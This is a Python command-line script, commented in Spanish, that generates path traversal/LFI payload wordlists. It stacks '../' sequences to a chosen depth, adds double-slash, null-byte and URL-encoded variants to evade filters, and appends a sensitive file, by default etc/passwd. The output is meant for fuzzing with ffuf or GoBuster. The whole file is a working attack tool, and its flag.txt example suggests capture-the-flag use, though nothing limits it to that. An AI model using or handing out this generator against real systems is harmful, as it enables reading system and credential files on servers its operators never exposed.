import os
import argparse
import sys

def generar_diccionario_lfi(max_profundidad, archivo_sensible, ubicacion_guardado):
    """Genera el diccionario de Path Traversal con el archivo sensible anexado."""
    
    # 1. Limpieza y preparación de inputs
    if archivo_sensible.startswith('/'):
        archivo_sensible = archivo_sensible[1:]
    
    nombre_base = archivo_sensible.replace('/', '_')
    nombre_archivo = f"lfi_payloads_{max_profundidad}_{nombre_base}.txt"
    ruta_completa_archivo = os.path.join(ubicacion_guardado, nombre_archivo)
    
    payloads_generados = []
    
    # Definiciones base
    base_payload = "../"
    doble_slash = "..//"
    encoded_dot_slash = "%2e%2e%2f" # URL-encoded de "../"
    
    print(f"\n⚙️ Generando payloads para '{archivo_sensible}' hasta {max_profundidad} niveles...")

    # --- Generación de Payloads ---
    for i in range(1, max_profundidad + 1):
        saltos = base_payload * i
        
        # 1. Payload Básico: ../ + archivo
        payloads_generados.append(saltos + archivo_sensible)
        
        # 2. Payload Doble Slash: ..// + archivo (Evasión de filtros)
        payloads_generados.append((doble_slash * i) + archivo_sensible)
        
        # 3. Payload con Null Byte (%00)
        payloads_generados.append(saltos + archivo_sensible + "%00")
        
        # 4. Payload con Encoding URL: %2e%2e%2f + archivo (Evasión de filtros)
        payloads_generados.append((encoded_dot_slash * i) + archivo_sensible)

    
    # --- Guardar en el archivo ---
    try:
        # Crea el directorio si no existe
        os.makedirs(ubicacion_guardado, exist_ok=True)
        
        with open(ruta_completa_archivo, 'w') as f:
            for payload in payloads_generados:
                f.write(payload + '\n')
        
        print(f"\n✅ Diccionario creado exitosamente.")
        print(f"Número total de payloads generados: {len(payloads_generados)}")
        print(f"Ubicación de guardado: {ruta_completa_archivo}")
        print("\n💡 Ahora puedes usar este archivo con ffuf o GoBuster. Ejemplo de uso: ?file=FUZZ")

    except Exception as e:
        print(f"\n❌ Error al escribir el archivo. Asegúrese de que la ruta sea válida. Error: {e}")


def main():
    """Configura los argumentos de línea de comandos."""
    parser = argparse.ArgumentParser(
        description="Generador de diccionarios para Path Traversal/LFI.",
        formatter_class=argparse.RawTextHelpFormatter
    )
    
    # Argumento Requerido: Profundidad
    parser.add_argument(
        '-d', '--depth', 
        type=int, 
        required=True, 
        help="Máxima profundidad de '../' a generar (ej. 15)."
    )
    
    # Argumento Opcional: Archivo sensible
    parser.add_argument(
        '-f', '--file', 
        type=str, 
        default="etc/passwd", 
        help="Archivo sensible a anexar a los payloads (ej. var/www/flag.txt).\nPor defecto: etc/passwd"
    )
    
    # Argumento Opcional: Ubicación
    parser.add_argument(
        '-o', '--output', 
        type=str, 
        default=os.getcwd(), 
        help="Ubicación de la carpeta donde guardar el diccionario.\nPor defecto: Directorio actual."
    )
    
    if len(sys.argv) == 1:
        parser.print_help(sys.stderr)
        sys.exit(1)
        
    args = parser.parse_args()

    # Validaciones
    if args.depth < 1 or args.depth > 50:
        print("Error: La profundidad debe estar entre 1 y 50.")
        sys.exit(1)
    
    # Llamar a la función principal con los argumentos
    generar_diccionario_lfi(args.depth, args.file, args.output)

if __name__ == "__main__":
    main()
